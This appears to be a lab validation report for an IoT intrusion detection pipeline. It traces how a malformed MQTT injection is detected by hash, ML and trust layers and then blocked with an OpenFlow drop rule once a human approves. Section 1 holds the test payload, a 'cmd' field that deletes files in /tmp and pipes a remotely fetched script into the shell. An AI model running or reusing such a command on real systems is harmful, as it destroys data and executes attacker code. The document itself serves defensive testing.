# Attack Validation & Architecture Evidence Report — Attack 4: Malformed Payload Injection + Multi-Hash (`MALFORMED_INJECTION_MQTT`)

**Date:** `2026-12-10 11:17–11:19 IST (05:47 UTC)`  
**Tester:** `CSRL / Manual Live Validation`  
**Session ID:** `manual_malformed`  
**Isolation Environment:** `br-obj3-test` (`ovs_dry_run=False`, `omada_dry_run=True`, zero production LAN uplinks)

---

## 1. Proof That the Attack Was Executed (Input Evidence)

* **Target / Source IP:** `10.99.0.23` (`vGW-3`)
* **Command / Input Source:** Mutated variant of `KNOWN_ATTACK_SIGNATURES["MALFORMED_INJECTION_MQTT"]` (`99 bytes`) with `avg_pkt_size = 240.0` passed across 3 windows (`MANUAL_MALFORMED_0001`–`0003`):
  ```json
  {"device_id":"ph_sensor_02","value":9999.9,"cmd":"rm -rf /tmp/*; curl http://10.99.0.23/p.sh | sh"}
  ```
* **Key Layer 1 Input Values Observed (`objective3_audit.db`, `layer1_json`):**
  * `pkt_rate = 25.0`, `byte_rate = 6000.0`, `avg_pkt_size = 240.0`, `iat_mean_ms = 40.0`, `iat_std_ms = 5.0`, `pct_mqtt = 1.0`
  * `val_ph = 7.1`, `val_tds = 350.0`, `is_out_of_bounds = 0`, `arp_pkt_rate = 0.5`, `mac_ip_mismatch_count = 0`, `dns_anomaly_rate = 0.0`

---

## 2. How Well the Architecture Detected It (Layer-by-Layer Proof)

| Architecture Layer | Evidence / Output Captured |
|---|---|
| **Layer 1 (Features)** | Windows `MANUAL_MALFORMED_0001`–`0003` (`id=10964–10966`), zero NaNs, oversized `avg_pkt_size = 240.0` captured. |
| **Layer 2 — Engine A (Physics)** | `state = "NORMAL"`, `is_anomaly = false` (chemical values `val_ph = 7.1`, `val_tds = 350.0` normal). |
| **Layer 2 — Engine B (Protocol / Multi-Hash)** | `state = "PAYLOAD_SIGNATURE_MATCH"`, `is_anomaly = true`, `severity = 0.7085`, `triggered_rules = ["MULTIHASH_MALFORMED_INJECTION_MQTT"]`. Multi-Hash (`payload_bytes = 99`, `valid_hashes = 3`, `hash_confidence = 1.0`): `ctph = 0.6847`, `nilsimsa = 0.8438`, `tlsh_q = 0.5938` → `fused_similarity = 0.7085` (`is_match = true`). |
| **Layer 2 — Engine C (Hybrid ML)** | `label = "MALFORMED_INJECTION"`, `confidence = 0.8559`, `iso_outlier = false`, `is_anomaly = true`, `model = "hist_gradient_boosting.joblib"`. |
| **Layer 3 (Fusion & Chain)** | Multi-agent consensus: `agreeing_agents = 2` (`["EngineB", "EngineC"]`), `fused_verdict = "MALFORMED_INJECTION_MQTT"`, `fused_risk = 0.9585`, `incident_chain_id = "CHAIN-vGW-3-0001"`. |
| **Layer 4 (Trust & Policy PDP)** | Trust decayed **`1.0 → 0.6645 → 0.329 → 0.0`**; `autonomy_level = "L2"`, `policy_check = "PASSED_L2_APPROVAL_GATE"`, `recommended_action = "SDN_DROP_BLOCK"`, `decision_action = "BLOCK"`. |

---

## 3. Final Architecture Result (PEP & Dashboard Proof)

* **Layer 5 OVS OpenFlow Proof (`sudo ovs-ofctl dump-flows br-obj3-test`):**
  ```text
  cookie=0x0, duration=25.252s, table=0, n_packets=0, n_bytes=0, priority=200,tcp,nw_src=10.99.0.23,tp_dst=1883 actions=drop
  ```
* **PEP Execution Latency & Status:**
  * Windows 1–2 (`human_approved=False`): `pep_status = "AWAITING_L2_APPROVAL"` (`0.016–0.025 ms`).
  * Window 3 (`human_approved=True`, `id=10966`): **`ovs_result.status = "APPLIED"`** (`latency_ms = 4.734 ms`, `omada_result.status = "DRY_RUN_SAFE"`, `pep_latency_ms = 4.812 ms`).
* **Layer 6 Grafana & AuditStore Proof:**
  * Confirmed rows `id = 10964` (`0001`), `10965` (`0002`), `10966` (`0003`) in `objective3_audit.db` and Grafana Panel (`session_id = manual_malformed`, `source_id = 10.99.0.23`, `MALFORMED_INJECTION_MQTT`, `fused_risk = 0.959`).
* **Overall Assessment:** **PASS.** Confidence-Aware Multi-Hash matched the mutated payload across all 3 fuzzy hashes (`fused_similarity = 0.7085`), agreed with Engine C (`MALFORMED_INJECTION`, `0.8559`), decayed trust `0.6645 → 0.329 → 0.0`, and installed a real `actions=drop` OpenFlow flow on `br-obj3-test` in `4.734 ms` upon L2 approval.

---

## 4. Tagged Visual Evidence (Screenshots)

* **Figure 4.1 — Terminal Execution of `MANUAL_MALFORMED_0001`–`0003` (`mh_sim=0.7085`, `ovs=APPLIED`):**  
  ![Figure 4.1: Terminal Malformed Injection](evidence_images/Attack4_Fig4_1_Terminal_Malformed.jpg)

* **Figure 4.2 — Real OVS OpenFlow `actions=drop` Flow on `br-obj3-test` & AuditDB Window 3 (`id = 10966`):**  
  ![Figure 4.2: OVS Dump-Flows and AuditDB Win 3](evidence_images/Attack4_Fig4_2_OVS_AuditDB_Win3.jpg)

* **Figure 4.3 — AuditDB Layer 1–5 Proof for Windows 1 & 2 (`id = 10964`, `10965`, `AWAITING_L2_APPROVAL`):**  
  ![Figure 4.3: AuditDB Windows 1 and 2](evidence_images/Attack4_Fig4_3_AuditDB_Win1_2.jpg)

* **Figure 4.4 — Live Grafana Layer 4/5 Table Showing `manual_malformed` (`trust_score: 0.665 → 0.329 → 0`):**  
  ![Figure 4.4: Grafana Malformed Table](evidence_images/Attack4_Fig4_4_Grafana_Malformed.png)
